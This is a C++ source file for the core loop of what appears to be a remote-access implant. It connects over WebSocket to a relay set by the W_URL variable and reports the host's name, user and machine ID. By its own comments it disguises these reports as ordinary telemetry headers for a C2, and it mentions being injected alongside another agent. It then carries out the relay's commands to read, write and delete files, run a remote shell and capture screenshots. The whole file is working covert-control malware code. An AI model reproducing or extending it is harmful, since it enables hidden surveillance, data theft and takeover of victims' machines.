#include "commands.h"
#include "runtime.h"
#include "websocket_client.h"
#include "shell.h"
#include "core/memory/memory.h"
#include "core/string/string.h"
#include "platform/system/environment.h"
#include "platform/system/random.h"
#include "platform/system/system_info.h"

/**
 * Appends a decimal number to the identity header block.
 *
 * @param writer Writer positioned at the current end of the header block.
 * @param value Number to render as decimal digits.
 * @return true if it fit, false if the buffer was exhausted (cursor unchanged).
 */
static BOOL WriteNumber(BinaryWriter &writer, UINT64 value)
{
    CHAR buf[24];
    StringUtils::UIntToStr(value, Span<CHAR>(buf, sizeof(buf)));
    return writer.WriteString(buf) != nullptr;
}

/**
 * Builds the identity header block sent with the root (/) WebSocket upgrade (API 1).
 *
 * @details Identity travels as HTTP headers. The relay
 * copies these headers into its agent events and /status; the C2 consumes them as
 * typed fields without parsing anything binary. Header names are deliberately
 * boring telemetry-client spellings (the relay also accepts the legacy X-Agent-*
 * forms from pre-rename builds). Two formats must stay stable:
 *  - X-Device-Id: the machine UUID in its canonical RFC 9562 form
 *    (8-4-4-4-12 lowercase) — the same value the host OS reports for the
 *    machine, so operators can cross-reference host inventories directly.
 *  - X-Client-Features: the 8-byte capability-category bitmap as lowercase hex.
 *
 * @param info Populated SystemInfo (the same data the old Hello response carried).
 * @param sessionKey Per-RUNTIME session key (X-Session-Id): a fresh random UUID
 *        minted once per process launch and reused on every reconnect — it names THIS
 *        runtime, not a connection, so the relay/C2 can tell agent runtimes apart on one
 *        machine while rows stay keyed by the machine uuid. Identifies, authorizes
 *        nothing. Nullptr/empty omits the header (pre-session-key build behavior).
 * @param out Output buffer for CRLF-terminated header lines (no trailing blank line).
 * @return Total header-block length, or 0 if the buffer was too small.
 */
/**
 * Copies a NUL-terminated string with every byte outside HTTP field-value
 * range (RFC 7230 Section 3.2: SP plus %x21-7E) replaced by '?'.
 *
 * @details Identity values come from the host environment; non-ASCII bytes
 * (locale hostnames/usernames) make CDN edges reject the whole upgrade with
 * 400 before the relay ever sees it.
 *
 * @param value Source string (may be null).
 * @param out Output buffer for the sanitized copy.
 * @return Pointer to out (empty string for null/empty input).
 */
static const CHAR *SanitizedHeaderValue(PCCHAR value, Span<CHAR> out)
{
    USIZE len = 0;
    if (out.Size() > 0)
    {
        out[0] = '\0';
        if (value != nullptr)
        {
            while (value[len] != '\0' && len < out.Size() - 1)
            {
                UINT8 b = (UINT8)value[len];
                out[len] = (b >= 0x20 && b <= 0x7E) ? (CHAR)b : '?';
                len++;
            }
            out[len] = '\0';
        }
    }
    return out.Data();
}

static USIZE BuildIdentityHeaders(const SystemInfo &info, const CHAR *sessionKey, Span<CHAR> out)
{
    const CHAR *hex = "0123456789abcdef";

    BinaryWriter writer{Span<UINT8>((UINT8 *)out.Data(), out.Size())};

    // Fixed 37-byte buffer (36 chars + NUL)
    CHAR uuid[37];
    (VOID)info.MachineUUID.ToString(Span<CHAR>(uuid, sizeof(uuid)));

    // Hostname/username are the only free-text values in the block.
    CHAR deviceName[256];
    CHAR userName[256];

    CapabilityMask mask = BuildCapabilityMask();

    // Each append fails cleanly (nullptr, cursor unchanged) when the buffer is
    // too small, so a single ok flag folds every overflow into one result.
    BOOL ok = true;
    ok = ok && writer.WriteString("X-Api-Version: ") != nullptr && WriteNumber(writer, AGENT_API_VERSION) && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-Device-Id: ") != nullptr && writer.WriteString(uuid) != nullptr && writer.WriteString("\r\n") != nullptr;
    // Per-RUNTIME key — NOT identity: rows stay keyed by the machine uuid above; a fresh
    // value per process launch distinguishes concurrent or succeeding runtimes on one
    // machine (e.g. this agent injected alongside a C# successor).
    if (sessionKey != nullptr && sessionKey[0] != '\0')
        ok = ok && writer.WriteString("X-Session-Id: ") != nullptr && writer.WriteString(sessionKey) != nullptr && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-Device-Name: ") != nullptr && writer.WriteString(SanitizedHeaderValue(info.Hostname, Span<CHAR>(deviceName, sizeof(deviceName)))) != nullptr && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-User-Id: ") != nullptr && writer.WriteString(SanitizedHeaderValue(info.Username, Span<CHAR>(userName, sizeof(userName)))) != nullptr && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-Device-Arch: ") != nullptr && writer.WriteString(info.Architecture) != nullptr && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-App-Arch: ") != nullptr && writer.WriteString(info.ProcessArchitecture) != nullptr && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-Platform: ") != nullptr && writer.WriteString(info.AgentPlatform) != nullptr && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-OS-Version: ") != nullptr && writer.WriteString(info.OSVersion) != nullptr && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-OS-Build: ") != nullptr && WriteNumber(writer, AGENT_BUILD_NUMBER) && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-Client-Commit: ") != nullptr && writer.WriteString(AGENT_COMMIT_HASH) != nullptr && writer.WriteString("\r\n") != nullptr;
    ok = ok && writer.WriteString("X-Client-Id: ") != nullptr && WriteNumber(writer, AGENT_NAME_ID) && writer.WriteString("\r\n") != nullptr;
    // No bitness header: the process arch header already carries the full
    // width, and x86_64/aarch64 are both 64-bit — a bare bit flag says nothing about which.
    ok = ok && writer.WriteString("X-Client-Features: ") != nullptr;
    for (USIZE i = 0; ok && i < CAPABILITY_MASK_BYTES; i++)
    {
        CHAR byte[3] = {hex[mask.Bits[i] >> 4], hex[mask.Bits[i] & 0xF], '\0'};
        ok = writer.WriteString(byte) != nullptr;
    }
    ok = ok && writer.WriteString("\r\n") != nullptr;

    return ok ? writer.GetOffset() : 0;
}

[[maybe_unused]] static const CHAR *CommandTypeName(UINT8 type)
{
    switch (type)
    {
    case CommandType::Command_GetDirectoryContent:
        return "GetDirectoryContent";
    case CommandType::Command_GetFileContent:
        return "GetFileContent";
    case CommandType::Command_GetFileChunkHash:
        return "GetFileChunkHash";
    case CommandType::Command_PutFileContent:
        return "PutFileContent";
    case CommandType::Command_CreateDirectory:
        return "CreateDirectory";
    case CommandType::Command_DeleteDirectory:
        return "DeleteDirectory";
    case CommandType::Command_DeleteFile:
        return "DeleteFile";
    case CommandType::Command_WriteShell:
        return "WriteShell";
    case CommandType::Command_ReadShell:
        return "ReadShell";
    case CommandType::Command_GetDisplays:
        return "GetDisplays";
    case CommandType::Command_GetScreenshot:
        return "GetScreenshot";
    case CommandType::Command_CloseShell:
        return "CloseShell";
    case CommandType::Command_Exit:
        return "Exit";
    case CommandType::Command_OpenShell:
        return "OpenShell";
    default:
        return "Unknown";
    }
}

INT32 start()
{
    // Resolve the relay URL from the W_URL environment variable at runtime.
    // There is no fallback: the agent will not run without an explicit endpoint.
    CHAR urlBuffer[512];
    USIZE urlLen = Environment::GetVariable("W_URL", Span<CHAR>(urlBuffer, sizeof(urlBuffer)));
    if (urlLen == 0)
    {
        LOG_ERROR("W_URL environment variable is not set; cannot start agent without a relay endpoint");
        return 0;
    }
    Span<const CHAR> urlSpan(urlBuffer, urlLen);

    Context context;
    // What this process remembers about the listener between dials, and the clock of the
    // current one: every connect, read and pause of the dial is cut to what it leaves
    DialMemory dialMemory;
    DialBudget budget = DialBudget::ForMilliseconds(DialBudgetMs);
    BOOL gaveUp = false;
    [[maybe_unused]] UINT32 failedLadders = 0;
    [[maybe_unused]] UINT32 connectionAttempt = 0;

    CommandHandler commandHandlers[CommandType::CommandTypeCount] = {nullptr};
    // Core (mandatory, always registered)
    commandHandlers[CommandType::Command_Exit] = Handle_ExitCommand;
#if SUPPORT_FILESYSTEM
    commandHandlers[CommandType::Command_GetDirectoryContent] = Handle_GetDirectoryContentCommand;
    commandHandlers[CommandType::Command_GetFileContent] = Handle_GetFileContentCommand;
    commandHandlers[CommandType::Command_GetFileChunkHash] = Handle_GetFileChunkHashCommand;
    commandHandlers[CommandType::Command_PutFileContent] = Handle_PutFileContentCommand;
    commandHandlers[CommandType::Command_CreateDirectory] = Handle_CreateDirectoryCommand;
    commandHandlers[CommandType::Command_DeleteDirectory] = Handle_DeleteDirectoryCommand;
    commandHandlers[CommandType::Command_DeleteFile] = Handle_DeleteFileCommand;
#endif
#if SUPPORT_SHELL
    commandHandlers[CommandType::Command_OpenShell] = Handle_OpenShellCommand;
    commandHandlers[CommandType::Command_CloseShell] = Handle_CloseShellCommand;
    commandHandlers[CommandType::Command_ReadShell] = Handle_ReadShellCommand;
    commandHandlers[CommandType::Command_WriteShell] = Handle_WriteShellCommand;
#endif
#if SUPPORT_DISPLAY
    commandHandlers[CommandType::Command_GetDisplays] = Handle_GetDisplaysCommand;
    commandHandlers[CommandType::Command_GetScreenshot] = Handle_GetScreenshotCommand;
#endif

    LOG_INFO("Agent starting, registered %d command handlers", (INT32)CommandType::CommandTypeCount);

    // Per-RUNTIME session key: minted ONCE per launch, reused on every reconnect below —
    // it names THIS runtime, not a connection (see BuildIdentityHeaders). A v4 UUID from
    // the hardware-seeded PRNG; uniqueness is all that matters — it identifies,
    // authorizes nothing.
    Random random;
    CHAR sessionKey[37];
    sessionKey[0] = '\0';
    (VOID)random.RandomUUID().ToString(Span<CHAR>(sessionKey, sizeof(sessionKey)));

    while (!context.shouldExit)
    {
        connectionAttempt++;
        LOG_INFO("Connection attempt #%u to %s", connectionAttempt, (PCCHAR)urlBuffer);

        // Identity rides the upgrade request as HTTP headers (API 1) — no Hello
        // frame. Built fresh per connection so a changed hostname/user follows
        // the reconnect. The session key is the exception: generated once above,
        // it rides every reconnect unchanged.
        SystemInfo identityInfo;
        GetSystemInfo(&identityInfo);
        CHAR deviceUuid[37];
        (VOID)identityInfo.MachineUUID.ToString(Span<CHAR>(deviceUuid, sizeof(deviceUuid)));
        LOG_DEBUG("Identity: host=%s user=%s device=%s os=%s", identityInfo.Hostname, identityInfo.Username, deviceUuid, identityInfo.OSVersion);
        CHAR identityHeaders[1024];
        USIZE identityHeadersLen = BuildIdentityHeaders(identityInfo, sessionKey, Span<CHAR>(identityHeaders, sizeof(identityHeaders)));
        if (identityHeadersLen == 0)
        {
            LOG_ERROR("Identity header block does not fit (attempt #%u)", connectionAttempt);
            return 0;
        }

        auto createResult = WebSocketClient::Create(urlSpan, Span<const CHAR>(identityHeaders, identityHeadersLen), &dialMemory, &budget);
        if (!createResult)
        {
            LOG_ERROR("Connection attempt #%u failed: unable to open WebSocket to %s (error: %e)", connectionAttempt, (PCCHAR)urlBuffer, createResult.Error());

            // The dial's clock ran out: nothing reached the listener in time
            if (budget.Expired())
            {
                LOG_ERROR("Giving up: the listener was not reached within the dial's time budget");
                gaveUp = true;
                break;
            }

            // Otherwise the ladder runs again after a pause that grows with each failure
            failedLadders++;
            UINT32 pause = budget.Bound(DialPauseMs * (failedLadders < 3 ? failedLadders : 3), DialPauseMs);
            LOG_DEBUG("Next attempt in %u ms", pause);
            Socket::Sleep(pause);

            if (budget.Expired())
            {
                LOG_ERROR("Giving up: the listener was not reached within the dial's time budget");
                gaveUp = true;
                break;
            }
            continue;
        }
        
        WebSocketClient &wsClient = createResult.Value();
        LOG_INFO("WebSocket connection established (attempt #%u)", connectionAttempt);

        [[maybe_unused]] UINT32 messageCount = 0;
        while (!context.shouldExit)
        {
            LOG_DEBUG("Waiting for next WebSocket message...");
            auto readResult = wsClient.Read();
            if (!readResult)
            {
                LOG_ERROR("WebSocket read failed after %u messages processed, reconnecting...", messageCount);
                break;
            }
            if (readResult.Value().Length < sizeof(UINT8))
            {
                LOG_ERROR("WebSocket received empty/undersized message (%u bytes), reconnecting...",
                          (UINT32)readResult.Value().Length);
                break;
            }

            messageCount++;
            PCHAR command = (PCHAR)(readResult.Value().Data);
            UINT8 commandType = command[0];
            command++;
            USIZE commandLength = readResult.Value().Length - sizeof(UINT8);

            // Correlation id: every command arrives as [opcode][corrId:u32le][payload...].
            // Strip it here (handlers see only their historical payload) and echo it in the
            // reply after the status: [status:u32le][corrId:u32le][body...]. Id 0 means
            // unmatched/absent — echoed verbatim.
            UINT32 correlationId = 0;
            if (commandLength >= sizeof(UINT32))
            {
                Memory::Copy(&correlationId, command, sizeof(correlationId));
                command += sizeof(UINT32);
                commandLength -= sizeof(UINT32);
            }

            LOG_INFO("Message #%u received: command=%s (0x%02x), payload_length=%u, ws_opcode=%d",
                     messageCount, CommandTypeName(commandType), (UINT32)commandType,
                     (UINT32)commandLength, (INT32)readResult.Value().Opcode);

            PCHAR response = nullptr;
            USIZE responseLength = sizeof(UINT32);

            if (commandType < CommandType::CommandTypeCount && commandHandlers[commandType])
            {
                LOG_DEBUG("Dispatching command %s to handler", CommandTypeName(commandType));
                commandHandlers[commandType](command, commandLength, &response, &responseLength, &context);
                if (response == nullptr)
                {
                    LOG_ERROR("Command %s produced no response buffer, reconnecting...", CommandTypeName(commandType));
                    break;
                }
                [[maybe_unused]] UINT32 statusCode = *(PUINT32)response;
                LOG_INFO("Command %s completed: status=%u, response_length=%u",
                         CommandTypeName(commandType), statusCode, (UINT32)responseLength);
            }
            else
            {
                LOG_ERROR("Unknown command type 0x%02x received, returning StatusUnknownCommand",
                          (UINT32)commandType);
                response = new CHAR[responseLength];
                if (response == nullptr)
                {
                    LOG_ERROR("Failed to allocate the unknown-command response, reconnecting...");
                    break;
                }
                *(PUINT32)response = StatusCode::StatusUnknownCommand;
            }

            // Send [status][correlationId][body]: the transport splices the echoed
            // correlation id between status and body in its masked frame buffer,
            // so no separate wire copy of the response is needed here.
            LOG_DEBUG("Sending response (%u bytes) to server", (UINT32)responseLength);
            auto writeResult = wsClient.WriteResponse(*(PUINT32)response, correlationId,
                                                      Span<const CHAR>(response + sizeof(UINT32),
                                                                       responseLength < sizeof(UINT32) ? 0 : responseLength - sizeof(UINT32)),
                                                      WebSocketOpcode::Binary);
            delete[] response;

            if (!writeResult)
            {
                LOG_ERROR("Failed to send response for command %s, reconnecting...", CommandTypeName(commandType));
                break;
            }
            LOG_INFO("Response sent successfully for command %s (%u bytes)", CommandTypeName(commandType), (UINT32)responseLength);
        }

        // The panel's listing cursors died with the session: no directory handle
        // stays open into the reconnect (a removable volume could not eject).
        context.listingCursors.CloseAll();
        LOG_WARNING("WebSocket session ended after %u messages, will attempt reconnection", messageCount);

        // The next dial starts with its own clock
        budget = DialBudget::ForMilliseconds(DialBudgetMs);
        failedLadders = 0;
    }

    // 0 = the listener could not be reached; 1 = a session ran and ended
    return gaveUp ? 0 : 1;
}
